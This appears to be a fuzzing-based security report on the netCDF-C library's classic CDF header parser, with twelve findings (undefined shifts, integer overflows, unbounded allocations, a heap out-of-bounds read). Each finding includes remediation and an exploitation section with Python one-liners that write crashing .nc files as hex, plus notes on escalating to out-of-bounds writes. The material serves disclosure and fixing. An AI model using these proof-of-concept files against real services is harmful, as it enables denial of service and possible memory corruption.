# netCDF-C

**Reproduced from**: fuzz harness / build script / seed corpus in this directory
**Weakness class**: CWE-125, CWE-190, CWE-758, CWE-789
**Upstream report**: (withheld for double-blind review)
**Evidence type**: AddressSanitizer, UndefinedBehaviorSanitizer

---

## Finding 1: Shift undefined behavior in ncx_get_uint32 on the CDF header-parsing path (UBSAN trap @ ncx.c:5408, 24 distinct crashing inputs)

- **Severity**: medium
- **CWE**: CWE-758
- **Location**: `libsrc/ncx.c:5408 in ncx_get_uint32 (generated from libsrc/ncx.m4 by m4)`

**Root cause.** On the classic-CDF (CDF-1/2/5) header-parsing chain, v1h_get_NCtype (libsrc/v1hpg.c:245) calls ncx_get_uint32 to read the 4-byte type field from the file. ncx_get_uint32 (libsrc/ncx.c, starting at line 5399, generated from libsrc/ncx.m4) assembles a 32-bit integer byte by byte; line 5408 is `*ip = (uint)(*cp++ << 24);`. `*cp` is an unsigned char that undergoes integer promotion to int before being shifted left by 24. When the attacker-supplied byte is >= 0x80 the result cannot be represented in int, which is exactly the shift-class undefined behavior UBSAN reports at that line. The build uses -fno-sanitize-recover=all, so the UB terminates the process with SIGILL - hence 24 distinct inputs reproduce with 100% reliability.

**Impact.** On any server or toolchain built with UBSAN (or any hardening build that treats UB as fatal), a few dozen bytes of forged .nc file with a large type field makes the parsing process die instantly with SIGILL: a reliable remote/local denial of service. More fundamentally this is language-level UB - the optimizer may assume anything about it (e.g. that a later type-range check already holds), so the same input has no guaranteed semantics in a non-instrumented build; it is a classic precursor to memory corruption.

**Remediation.** 1) Perform the shift on an unsigned value, e.g. `*ip = ((uint)(*cp++) << 24);`, or `memcpy` plus an explicit byte-order conversion, eliminating the shift UB caused by signed promotion. 2) Validate the type field immediately after reading it (return NC_EBADTYPE when it falls outside NC_BYTE..NC_STRING) instead of parsing on with an arbitrary value. 3) Add -fsanitize=undefined to the regular CI gate.

**Exploitation.** Attacker-controlled: any byte sequence in the file header (the type field is read by v1h_get_NCtype while parsing the dim/var arrays, and the attacker also controls how many dims/attrs/vars exist, so the 4-byte read can be triggered repeatedly).
Practical impact: SIGILL crash = denial of service; combined with optimizer assumptions about UB it could be amplified into out-of-bounds access (no memory corruption derived from this entry was observed in this task - to be honest, an isolated shift UB is not RCE).
Exploit steps:
  1) Build any valid CDF header and place a byte >= 0x80 in the type-field position (the 16 bytes below do exactly that);
  2) Deliver it through any .nc-accepting entry point - nc_open/nc_open_mem (upload endpoint, ncdump, batch pipeline, desktop app);
  3) The parse traps inside v1h_get_NCtype and the process exits with 132 (128+SIGILL).
Exploit code (Python, generates the minimal POC):
```python
open('poc_ncx_shift.bin','wb').write(bytes.fromhex('4344460100a2a2a2a2a2a2a2a2a2a2a2'))
```
Note the 1 request : 1 process-kill amplification of a 16-byte file.

---

## Finding 2: Undefined behavior in ncx_get_off_t while reading a variable's begin offset in v1h_get_NC_var (UBSAN trap @ v1hpg.c:1081, 7 distinct crashing inputs)

- **Severity**: medium
- **CWE**: CWE-758
- **Location**: `libsrc/v1hpg.c:1081 (ncx_get_off_t inlined, ncx.c:5383) in v1h_get_NC_var`

**Root cause.** v1h_get_NC_var (libsrc/v1hpg.c:1081) uses ncx_get_off_t to read each variable's begin offset; the width (4 or 8 bytes) comes from the file magic. ncx_get_off_t (libsrc/ncx.c, from line 5383) assembles attacker-controlled bytes into a 64-bit signed off_t as `*lp = ((off_t)(*cp++) << 56); ...`; when the first byte is >= 0x80 the `<< 56` result cannot be represented in off_t (int64), tripping UBSAN's shift/overflow check. With -fno-sanitize-recover=all the UB is fatal (SIGILL). Note that the field has no upper-bound validation at all, so begin can take any 64-bit value and flows into the later NC_computeshapes/NC_check_voffs range arithmetic.

**Impact.** As in vuln-1: on UBSAN builds a few dozen bytes reliably kill the parsing process (DoS). Additionally what is read here is a variable's in-file offset, and the attacker can set it to an arbitrary 64-bit value that is never rejected - this is the upstream entry for the memio/NC_varoffset out-of-bounds read/write class (static analysis D2/D3); once any downstream code computes a buffer address from that offset it becomes a real out-of-bounds access, so this is also a precursor defect of a memory-corruption chain.

**Remediation.** 1) Assemble bytes in ncx_get_off_t using an unsigned type before shifting (`((uint64_t)(*cp++) << 56)`) to remove the signed-shift UB. 2) Validate begin right after reading it: it must lie within [header size, input length], otherwise return NC_EINVAL; relative checks (begin_var<=begin_rec) in NC_computeshapes are not sufficient. 3) Add a global sanity check for 64-bit length fields on top of check_v1hs.

**Exploitation.** Attacker-controlled: every variable's begin field (8 bytes, 4 for CDF-1/2, never range-checked), plus dimension lengths and the variable count.
Practical impact: on UBSAN builds a reliable DoS; on ordinary builds the field feeds directly into offset arithmetic and is the necessary input for building out-of-bounds reads/writes (see static analysis D2: memio.guarantee's offset+extent wraparound defeats the bounds check, after which ncx_getn_* memcpy becomes a heap out-of-bounds read).
Exploit steps (DoS):
  1) Take the 160 bytes below (a valid CDF-1 header) with a variable's begin first byte set to 0x98 (>=0x80);
  2) Deliver it to an nc_open_mem entry point;
  3) It traps inside ncx_get_off_t and the process exits 132.
Exploit code (Python):
```python
open('poc.bin','wb').write(bytes.fromhex('43444601000000000000000a000000020000000564696d5f78000000000000040000000564696d5f79000000000000030000000c00000001000000057469746c65000000000000020000000568656c6c6f0000000000000b0000000100000004646174610000000200000001000000000000000c0000000100000005756e69747300000000000002000000036d2f730000000004000000309800009c00010203'))
```

---

## Finding 3: Signed integer overflow while NC_computeshapes computes variable layout (UBSAN trap @ v1hpg.c:1267, top frame var.c:520, 7 distinct crashing inputs)

- **Severity**: medium
- **CWE**: CWE-190
- **Location**: `libsrc/v1hpg.c:1267 (NC_computeshapes) -> libsrc/var.c:520/522 (NC_var_shape)`

**Root cause.** After parsing the header, nc_get_NC calls NC_computeshapes (libsrc/v1hpg.c:1247ff) which computes each variable's shape and length; line 1267 is `status = NC_var_shape(*vpp, &ncp->dims);`. NC_var_shape (libsrc/var.c) multiplies the dimension lengths (all attacker-controlled; v1h_get_size_t reads 64 bits under CDF-5 with no upper-bound check) into product, computes `varp->len = product * (off_t)varp->xsz;` at var.c:520, and then rounds up to 4 bytes with `varp->len += 4 - varp->len % 4;` at var.c:522. All of these are signed (off_t) operations; with large enough dimension lengths the multiplication and the following rounding addition overflow, and UBSAN pins the check at var.c:520 with the caller at v1hpg.c:1267/1285.

**Impact.** On UBSAN builds: a reliable SIGILL crash (DoS). On ordinary builds: the overflowed varp->len/begin_rec becomes negative or tiny, and the subsequent NC_check_vlens, NC_varoffset and read-extent arithmetic all build on that wrong length, which can lead directly to out-of-bounds reads (data disclosure) or writes (memory corruption) - the cause of a high-severity defect.

**Remediation.** 1) Replace the raw multiplication/addition in NC_var_shape with __builtin_mul_overflow / __builtin_add_overflow (or unsigned arithmetic plus explicit checks) and return NC_ERANGE on overflow. 2) Range-check every 64-bit length field at v1h_get_size_t (e.g. nelems > SIZE_MAX/sizeof(void*), or relative to the input length). 3) Follow NC_check_vlens' intent and move validation ahead of the shape computation.

**Exploitation.** Attacker-controlled: the dimension-length array (8 bytes per dim under CDF-5, taken straight from the file), variable count, per-variable dim references.
Practical impact: DoS on UBSAN/assert builds, and the cause of downstream out-of-bounds access on ordinary builds. Concrete chain: dimension length ~0x8000000000000000 -> product overflows negative -> varp->len negative -> NC_check_vlens/NC_varoffset compute a wrong file offset -> nc_get_vara/nc_get_var read at that offset -> out-of-bounds read (disclosure) / write (heap metadata corruption).
Exploit steps:
  1) Use the 144 CDF-5 bytes below (dim length field in the 0x...8000 range);
  2) Open via nc_open_mem and it traps inside NC_computeshapes->NC_var_shape;
  3) To demonstrate OOB on an ordinary build, additionally read that variable with nc_get_vara (the harness already covers that API).
Exploit code (Python):
```python
open('poc_varc520_sigill.bin','wb').write(bytes.fromhex('4344460500000000000000000000000a0000000000000001000000000000000164000000b9000000000000020000000c00000000000000000000000b0000000000000001000000000000000176000000000000000000000100000000000000000000000c00000000000000000000000b0000000000000008000000000000008000000000000000000000000000000000'))
```

---

## Finding 4: Unvalidated CDF-5 name-length field makes new_NC_string request an exabyte-scale allocation (ASAN allocation-size-too-big @ dstring.c:245, 6 distinct crashing inputs)

- **Severity**: medium
- **CWE**: CWE-789
- **Location**: `libdispatch/dstring.c:245 in new_NC_string (called from v1hpg.c:319 v1h_get_NC_string)`

**Root cause.** v1h_get_NC_string (libsrc/v1hpg.c:315) reads the name length nchars with v1h_get_size_t; the CDF-5 branch reads a raw 8-byte unsigned value and assigns it to size_t with no upper-bound check at all. nchars is then passed to new_NC_string (libdispatch/dstring.c), which only guards against size_t wraparound (dstring.c:236 `slen > SIZE_MAX - M_RNDUP(sizeof(NC_string)) - 1`) and places no limit on whether the length is plausible. So dstring.c:245 executes `malloc(M_RNDUP(sizeof(NC_string)) + slen + 1)` with 0x2a2a2a2a2a2a2a3b (~3 EB), an unsatisfiable size that the ASAN allocator refuses, aborting the process.

**Impact.** Remote denial of service: a ~100-byte malformed .nc file crashes any process that parses it (especially reliably under ASAN or memory-limited environments). Even when malloc returns NULL and the caller falls into the NC_ENOMEM path, a 3-EB resource request has already been issued, which can take down a service on 32-bit or quota-limited deployments.

**Remediation.** 1) In v1h_get_NC_string compare nchars with the number of bytes actually remaining (a name cannot be longer than the file) and return NC_EINVAL otherwise. 2) Impose a hard cap on every header-driven length (e.g. NC_MAX_NAME or a multiple of the input size). 3) Add the same explicit rejection in new_NC_string as defence in depth.

**Exploitation.** Attacker-controlled: every name length in header parsing (dim/attr/var names all go through the same v1h_get_size_t path) plus the element counts.
Practical impact: denial of service (process abort or memory exhaustion); no valid data structure is needed - the length field alone suffices.
Exploit steps:
  1) Take the 128 CDF-5 bytes below with a name length of 0x2a2a2a2a2a2a2a3b;
  2) Upload/open the file; the server enters new_NC_string while parsing a variable name;
  3) The process aborts immediately on ASAN allocation-size-too-big (exit 134).
Exploit code:
```python
open('poc_dstring_alloc.bin','wb').write(bytes.fromhex('4344460500000000000000000000000a000000000000000100000000000000016400000000000000000000020000000c00000000000000000000000b0000000000000001000000000000000176000000000000000000000100000000000000000000000c0000000000002a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a'))
```

---

## Finding 5: Missing overflow check in the attribute-array allocation: v1h_get_NC_attrarray mallocs straight from a header length (ASAN OOM / allocation-size-too-big @ v1hpg.c:894, 4 distinct crashing inputs)

- **Severity**: high
- **CWE**: CWE-190
- **Location**: `libsrc/v1hpg.c:894 in v1h_get_NC_attrarray`

**Root cause.** v1h_get_NC_attrarray first reads the attribute count nelems via v1h_get_size_t (4 bytes for CDF-1/2, a raw 8-byte unsigned for CDF-5, never upper-bound checked), then at v1hpg.c:894 does `ncap->value = malloc(ncap->nelems * sizeof(NC_attr *));`. The sibling dim array (v1hpg.c:544) and var array (v1hpg.c:1203) both guard with `nelems > SIZE_MAX/sizeof(...)`; the attribute array is the one place that forgot - that asymmetry is the defect. nelems = 0x69000001 requests 13.6 GB (OOM) and larger values wrap the multiplication, issuing 1.1 TB..EB requests that ASAN refuses outright.

**Impact.** A file of a few dozen to ~150 bytes makes the parsing process crash / be rejected by the allocator (denial of service). More seriously the missing check can escalate to heap corruption: static analysis D1 notes that when nelems makes `nelems * sizeof(NC_attr *)` wrap to 0, malloc(0) returns a tiny buffer while `ncap->nalloc = ncap->nelems` stays huge, so the following `for(app = ncap->value; app < &app[ncap->nelems]; app++) *app = attrp;` quickly writes past the real capacity of that tiny allocation - a heap out-of-bounds write that can be used to corrupt heap layout.

**Remediation.** 1) Add the same guard the dim/var arrays use just before v1hpg.c:894: `if (ncap->nelems > SIZE_MAX / sizeof(NC_attr *)) return NC_ERANGE;`. 2) Add a resource bound as well (nelems cannot exceed input size / minimum attr record size). 3) Route all three array allocations through one helper that performs overflow and size-cap checks, preventing this class of asymmetry from recurring.

**Exploitation.** Attacker-controlled: the attribute count nelems in the CDF header (4 or 8 bytes, unvalidated) and the attribute records that follow.
Impact comparison:
  - 13.6 GB request (OOM): kills a memory-capped service or makes ASAN/allocator abort - reliable DoS.
  - Wraparound to malloc(0): since nalloc stays huge the write loop overruns the heap, i.e. memory corruption that can be exploited further (this task observed the OOM / allocation-too-big variants; the wraparound-write variant is pointed out by static analysis and was not hit by this fuzz run - stated honestly here).
Exploit steps:
  1) Use the 64 bytes below (OOM variant) or the wraparound variant to build a CDF header with a huge attribute count;
  2) Deliver to nc_open_mem;
  3) The process aborts inside v1h_get_NC_attrarray.
Exploit code (sketch of the wraparound variant, CDF-5):
```python
import struct
hdr = b'CDF\x05' + b'\x00'*4          # magic + numrecs
hdr += struct.pack('>Q', 2)            # ndims
hdr += b'\x00'*4 + struct.pack('>Q',0x2000000000000000)  # dim nelems
open('poc_attr_wrap.bin','wb').write(hdr)
```

---

## Finding 6: Unvalidated attribute value length makes new_x_NC_attr allocate enormous sizes (ASAN OOM / allocation-size-too-big @ attr.c:91, 4 distinct crashing inputs)

- **Severity**: medium
- **CWE**: CWE-789
- **Location**: `libsrc/attr.c:91 in new_x_NC_attr (generated from libsrc/attr.m4; called from v1hpg.c:767 v1h_get_NC_attr)`

**Root cause.** v1h_get_NC_attr (libsrc/v1hpg.c:767) reads an attribute's element count nelems from the header and calls new_x_NC_attr(attrp->name, type, nelems) to allocate the value buffer. new_x_NC_attr (libsrc/attr.m4:79ff, generated into attr.c) computes `xsz = ncx_len_NC_attrV(type, nelems)` (element width x element count, both header-controlled). The single guard `if(sz > SIZE_MAX - xsz) return NULL;` (attr.m4:91) only prevents size_t wraparound and limits nothing about plausibility, so the malloc at attr.c:91 requests 0x1d5b9a5f8 (~7.9 GB, OOM) or 0x4200000000000028 (~4.7 EB, above ASAN's cap).

**Impact.** Remote denial of service: a 64-144 byte file makes the parsing process OOM or be aborted by the allocator. The same attribute length drives the later memcpy(value, gsp->pos, nget) (v1hpg.c:720); if the length is wrapped or truncated (e.g. the ncx_len_NC_attrV multiplication overflowing on 32-bit builds) this field escalates from DoS to a heap out-of-bounds write, so a real upper bound - not just a wraparound guard - is required.

**Remediation.** 1) In v1h_get_NC_attr compare nelems with the bytes actually remaining (gsp->end - gsp->pos divided by element width) and return NC_EINVAL otherwise. 2) Add an absolute cap in new_x_NC_attr (reject nelems > NC_MAX_ATTR_LEN). 3) Compute xsz with __builtin_mul_overflow.

**Exploitation.** Attacker-controlled: the attribute element count and type (which sets element width), plus the position of the attribute record.
Practical impact: reliable DoS (1 request -> 1 process kill); on quota-limited deployments it exhausts the quota directly.
Exploit steps:
  1) Build a CDF-1 (variant A, 144 bytes) or CDF-5 (variant B, 64 bytes) header with a huge attribute length;
  2) Parse it via nc_open_mem/nc_open;
  3) The process aborts in new_x_NC_attr's malloc (exit 134).
Exploit code:
```python
open('poc_attrc91_oom.bin','wb').write(bytes.fromhex('43444601000000000000000a000000020000000564696d5f78000000000000040000000564696d5f79000000000000030000000c000000010000003b7469746c65000000000000020000000568656c6c6f0000000000000b0000000100000004646174610000000200000001000000000000000c0000000100000005756e69747300000000000002000000036d2f7300'))
```

---

## Finding 7: Missing bounds check when reading CDF-5 numrecs lets ncx_get_uint64 read past the heap buffer (ASAN heap-buffer-overflow @ ncx.c:5436)

- **Severity**: high
- **CWE**: CWE-125
- **Location**: `libsrc/ncx.c:5436 in ncx_get_uint64 (generated from libsrc/ncx.m4), called from libsrc/v1hpg.c:1544 in nc_get_NC`

**Root cause.** When reading a CDF-5 header, nc_get_NC handles the numrecs field with `if (gs.version == 5) { ... ncx_get_uint64((const void **)(&gs.pos), &tmp); }` (libsrc/v1hpg.c:1540-1546). Unlike other fields it does not call check_v1hs first to verify the remaining readable bytes, so ncx_get_uint64 dereferences 8 bytes unconditionally. ncx_get_uint64 (libsrc/ncx.c, from line 5421) reads byte by byte (`*ullp = (unsigned long long)(*ullp | (unsigned long long)(*cp++) << 16);` and friends); by the 6th byte (line 5436) the pointer has already passed the end of the 9-byte input. ASAN reports READ of size 1 at an address exactly 0 bytes after a 9-byte heap region.
In short: the CDF-5 numrecs path is missing one length check and simply trusts the file length.

**Impact.** The out-of-bounds read happens on a mere 9-byte input, so the attack surface is very wide (anything that hands .nc content to nc_open_mem). The byte read is used as part of numrecs, so the record count becomes arbitrary and propagates into the later NC_check_vlens / record-range arithmetic. The 9-byte sample here yields a 1-byte OOB read (process abort), but the same defect can leak more heap data when longer numrecs are read - both a disclosure and a DoS risk.

**Remediation.** 1) Before the ncx_get_uint64 call at v1hpg.c:1544 add `status = check_v1hs(&gs, X_SIZEOF_INT64); if (status != NC_NOERR) goto unwind_get;`, matching the other fields. 2) Make low-level readers such as ncx_get_uint64/ncx_get_uint32 detect exhaustion (or at least guarantee check_v1hs is executed at every call site). 3) Add a regression test with a magic-only input.

**Exploitation.** Attacker-controlled: the total input length and content - a file starting with CDF\x05 and 9..12 bytes long is enough.
Practical impact:
  - Direct: a 1-byte out-of-bounds read -> process abort on ASAN builds (DoS);
  - Amplification: the byte read becomes part of numrecs, letting the attacker set the internal record count arbitrarily and skew later offset/length arithmetic;
  - Disclosure precondition: leaked heap content is only observable if numrecs is echoed into logs or error messages; no such leak path was observed in this task, so the honest verdict is DoS-first plus an out-of-bounds read defect.
Exploit steps:
  1) Write the 9 bytes below;
  2) Hand it to any nc_open_mem caller;
  3) The process aborts in ncx_get_uint64 after the OOB read (exit 134).
Exploit code (one line):
```python
open('poc_ncx5436_hbo.bin','wb').write(bytes.fromhex('434446054643445401'))
```

---

## Finding 8: Var-array allocation trusts a header length with no size cap: v1h_get_NC_vararray requests 13.8 GB (ASAN out-of-memory @ v1hpg.c:1205)

- **Severity**: medium
- **CWE**: CWE-789
- **Location**: `libsrc/v1hpg.c:1205 in v1h_get_NC_vararray`

**Root cause.** v1h_get_NC_vararray reads the variable count nelems from the header. v1hpg.c:1203 already guards against wraparound (`if (ncap->nelems > SIZE_MAX / sizeof(NC_var *)) return NC_ERANGE;`), but that only guarantees the multiplication does not wrap; it does not bound whether the count could plausibly come from a real file. With nelems = 0x6700001, calloc(1, nelems*8) requests 0x338000008 (13.8 GB), which aborts under a cgroup/container memory quota or ASAN. This is the classic 'overflow check present, resource cap absent' defect.

**Impact.** Remote DoS: a 96-byte file makes the server attempt a 13.8 GB allocation during header parsing, OOM-killing or aborting small-memory containers; a multi-tenant service can be hit repeatedly.

**Remediation.** 1) Cap nelems: it must not exceed input_size / minimum-variable-record-size, or a fixed ceiling (e.g. 1<<20). 2) Apply the same quota-aware wrapper to calloc-style allocations too.

**Exploitation.** Attacker-controlled: the variable count nelems (4 bytes in CDF-1, 8 in CDF-5, straight from the header, unvalidated).
Practical impact: denial of service. Without a memory limit and with the caller's NULL check, the 13.8 GB calloc safely returns NC_ENOMEM, but address space is still grown on demand (calloc typically mmaps and zeroes), which pressures tight machines anyway; with ASAN or cgroup limits it aborts/gets killed outright.
Exploit steps:
  1) Write the 96 bytes below;
  2) Keep submitting to the parsing endpoint to sustain memory pressure (each request asks for >10 GB);
  3) The process dies with ASAN out-of-memory (exit 134).
Exploit code:
```python
open('poc_v1hpg1205_oom.bin','wb').write(bytes.fromhex('43444601000000000000000a000000020000000564696d5f78000000000000040000000564696d5f79000000000000030000000c00000001000000057469746c65000000000000020000000568656c6c6f0000000000000b6700000100000004'))
```

---

## Finding 9: Dimension-count-driven hash table allocation: NC_hashmapnew requests 16 GB (ASAN out-of-memory @ nchashmap.c:188; caller v1hpg.c:551 ignores the return value)

- **Severity**: medium
- **CWE**: CWE-789
- **Location**: `libdispatch/nchashmap.c:188 in NC_hashmapnew (called from libsrc/v1hpg.c:551 in v1h_get_NC_dimarray)`

**Root cause.** After reading the dimension count nelems, v1h_get_NC_dimarray also builds a hash table via NC_hashmapnew(ncap->nelems) (libsrc/v1hpg.c:551). NC_hashmapnew (libdispatch/nchashmap.c) multiplies startsize by 4/3, rounds up to the next prime, and calls calloc(sizeof(NC_hentry), startsize); with a large file-supplied nelems (0x3c00000c8 = 16.1 GB requested here) that single call exhausts memory. In addition the dimarray call site ignores the return value while the vararray site (v1hpg.c:1211) checks it - another sibling inconsistency.

**Impact.** Remote DoS: a 16-byte file triggers a 16 GB allocation request. Because the dimarray path ignores NC_hashmapnew's return value, a NULL from the allocator would still be dereferenced later, i.e. a NULL-pointer dereference crash that memory limits cannot mask.

**Remediation.** 1) Bound nelems to a value proportional to the input size before calling NC_hashmapnew. 2) Check the return value at v1hpg.c:551 (as the 1211 site does) and return NC_ENOMEM on failure. 3) Cap startsize inside NC_hashmapnew itself (currently only the SIZE_MAX/4 multiplication is guarded).

**Exploitation.** Attacker-controlled: the dimension count (4 bytes CDF-1 / 8 bytes CDF-5, unvalidated).
Practical impact: DoS; because the return value is unchecked, a NULL dereference is layered on top in allocator-failure environments.
Exploit steps:
  1) Write the 16 bytes below (CDF-1 header with a huge dimension count);
  2) Deliver to nc_open_mem;
  3) The process aborts in NC_hashmapnew's calloc with ASAN out-of-memory (exit 134).
Exploit code:
```python
open('poc_nchashmap_oom.bin','wb').write(bytes.fromhex('43444601000000000000000a12000002'))
```

---

## Finding 10: check_v1hs performs a bounds check with pointer arithmetic, which is itself undefined behavior (UBSAN trap @ v1hpg.c:126, triggered by a 16-byte input)

- **Severity**: medium
- **CWE**: CWE-758
- **Location**: `libsrc/v1hpg.c:126 in check_v1hs`

**Root cause.** check_v1hs (libsrc/v1hpg.c) is the master bounds check for header parsing and is written as `if((char *)gsp->pos + nextread <= (char *)gsp->end) return NC_NOERR;`. It adds the header-supplied length nextread to the current read pointer and compares the resulting pointer with the buffer end. When nextread is a huge attacker value (a 64-bit unsigned under CDF-5), `gsp->pos + nextread` computes an address outside the buffer object, which is undefined behavior per the C standard (out-of-range pointer arithmetic); UBSAN catches it as a trap at line 126. Worse, once UB occurs the compiler may assume the pointer addition never overflows and fold this bounds test to always-true, defeating every downstream length check.

**Impact.** On UBSAN builds: a reliable SIGILL crash (DoS). On ordinary builds: this check is the single gate of the whole length-trust chain, and if it is optimized away the memcpy(value, gsp->pos, nget) at v1hpg.c:720 and the ncx_getn_* bulk copies all execute with the attacker-supplied length - turning directly into heap out-of-bounds reads/writes. This is one of the highest-leverage defects here.

**Remediation.** 1) Rewrite it without out-of-range pointer arithmetic: `if (nextread <= (size_t)((char *)gsp->end - (char *)gsp->pos)) return NC_NOERR;` (compute the legal difference first, then compare integers). 2) Additionally cap nextread by the total buffer size. 3) Constrain lengths to size_t range at every call site.

**Exploitation.** Attacker-controlled: any length field that reaches check_v1hs (numrecs, dim/attr/var counts, name lengths, attribute lengths, ...).
Practical impact: DoS on UBSAN; on ordinary builds a precondition for bypassing length validation, which can be amplified into out-of-bounds reads/writes.
Exploit steps:
  1) Write the 112 CDF-5 bytes below with a large length field handled by check_v1hs;
  2) Deliver to nc_open_mem;
  3) The process traps in check_v1hs inside v1h_get_NC_attrarray (top frame v1hpg.c:126, exit 132).
Exploit code:
```python
open('poc_v1hpg126.bin','wb').write(bytes.fromhex('4344460500000000000000000000000a000000000000000100000000000000016400000000000000000000020000000c00000000000000000000000b0000000000000001000000000000000176000000000000000000000100000000000000000000000c80000000000000000000000c'))
```

---

## Finding 11: Signed off_t addition overflow in NC_computeshapes (UBSAN trap @ v1hpg.c:1271, begin/len accumulation in the IS_RECVAR branch)

- **Severity**: medium
- **CWE**: CWE-190
- **Location**: `libsrc/v1hpg.c:1271 (IS_RECVAR branch; the overflowing arithmetic is v1hpg.c:1275/1285: ncp->recsize += (*vpp)->len; ncp->begin_rec = (*vpp)->begin + (off_t)(*vpp)->len;)`

**Root cause.** While iterating variables, NC_computeshapes (libsrc/v1hpg.c:1247ff) accumulates header-supplied begin and len into the record-region bookkeeping: `ncp->recsize += (*vpp)->len;` (1275) and `ncp->begin_rec = (*vpp)->begin + (off_t)(*vpp)->len;` (1285), both inside the `if(IS_RECVAR(*vpp))` branch (1271). begin comes from ncx_get_off_t in v1h_get_NC_var (never range-checked) and len from v1_get_size_t (raw 64-bit under CDF-5) - both are attacker-controlled signed 64-bit quantities, so the addition overflows and UBSAN reports 'Integer addition overflowed' (inlined trap pinned at v1hpg.c:1271, call site 1285).

**Impact.** On UBSAN builds: a reliable SIGILL (DoS). On ordinary builds: begin_rec/recsize overflow to negative or tiny values, and recsize sets the record-variable stride while begin_rec sets the record start offset - both feed directly into the offset arithmetic of nc_get_vara-style reads, so reads/writes may land at wrong offsets (OOB read disclosing data / OOB write corrupting the heap).

**Remediation.** 1) Use __builtin_add_overflow for both accumulations and return NC_ERANGE on overflow. 2) Validate begin against the input range right after v1h_get_NC_var reads it. 3) Give NC_check_voffs/NC_check_vlens absolute upper bounds, not merely monotonicity checks.

**Exploitation.** Attacker-controlled: a variable's begin offset (8 bytes) and len (8 bytes), plus the dimension layout that makes it a record variable (first dim NC_UNLIMITED).
Practical impact: DoS on UBSAN; on ordinary builds it corrupts the record-region offset arithmetic, and reads through nc_get_vara can then access out of bounds.
Exploit steps:
  1) Write the 144 CDF-5 bytes below (begin = 0x7ffffffffffffff0, large len, so the addition overflows);
  2) Deliver to nc_open_mem - it traps in NC_computeshapes during header parsing;
  3) The process exits 132 (128+SIGILL).
Exploit code (Python):
```python
open('poc_v1hpg1271.bin','wb').write(bytes.fromhex('4344460500000000000000000000000a000000000000000100000000000000016400000000000000000000020000000c00000000000000000000000b0000000000000001000000000000000176000000000000000000000100000000000000000000000c00000000000000000000000a00000000000000087ffffffffffffff000000000000000000000100000000000'))
```

---

## Finding 12: Signed overflow of varp->len (multiplication / alignment addition) in NC_var_shape (UBSAN trap @ var.c:520, CDF-1 input)

- **Severity**: medium
- **CWE**: CWE-190
- **Location**: `libsrc/var.c:520 in NC_var_shape (varp->len = product * (off_t)varp->xsz; overflow surfaces at var.c:522 varp->len += 4 - varp->len % 4;)`

**Root cause.** NC_var_shape (libsrc/var.c) multiplies the header dimension lengths into product, computes `varp->len = product * (off_t)varp->xsz;` at var.c:520, and then rounds to 4 bytes with `varp->len += 4 - varp->len % 4;` at var.c:522. Both operations are off_t (signed 64-bit), and the dimension lengths and xsz are entirely attacker-chosen (CDF-1 needs no 64-bit field at all: multiplying 32-bit dimension lengths already exceeds 2^63). The 160-byte CDF-1 input below makes this expression overflow; UBSAN reports 'Integer addition overflowed' with the check pinned at var.c:520 and the call site at var.c:522. This is the same code as vuln-3 (var.c:520/522); here it is reached directly from a CDF-1 input without going through the NC_computeshapes record branch.

**Impact.** On UBSAN builds: a reliable SIGILL (DoS). On ordinary builds: varp->len overflows negative, corrupting that variable's length/offset semantics, and flows into NC_check_vlens and the offset arithmetic of nc_get_vara/nc_get_var - a direct cause of out-of-bounds reads/writes.

**Remediation.** 1) Rewrite var.c:520 and 522 with __builtin_mul_overflow / __builtin_add_overflow and return NC_ERANGE on overflow. 2) Bound each dimension length and the product at the entry of NC_var_shape (e.g. product <= (2^63-1)/xsz).

**Exploitation.** Attacker-controlled: dimension lengths (4 bytes each in CDF-1, can be ~0x7fffffff), dimension count, and the variable type (which sets xsz).
Practical impact: DoS on UBSAN; on ordinary builds a wrong varp->len makes later reads use the wrong length/offset, allowing out-of-bounds access.
Exploit steps:
  1) Write the 160 CDF-1 bytes below (huge dimension lengths);
  2) nc_open_mem traps in NC_computeshapes->NC_var_shape;
  3) The process exits 132.
Exploit code:
```python
open('poc_varc520.bin','wb').write(bytes.fromhex('43444601000000120000000a000000020000000564696d0100000000f6ffff03000000056400000000000000000000000000000c00000001000000057469746c65000000000000020000000568656c6c6f0000000000000b0000000100000004646174610000000200000000000000000000000c0000000100000005756e69747700000000000002000000036d2f62000000000700000030000000f2f2f2f2f2'))
```

---
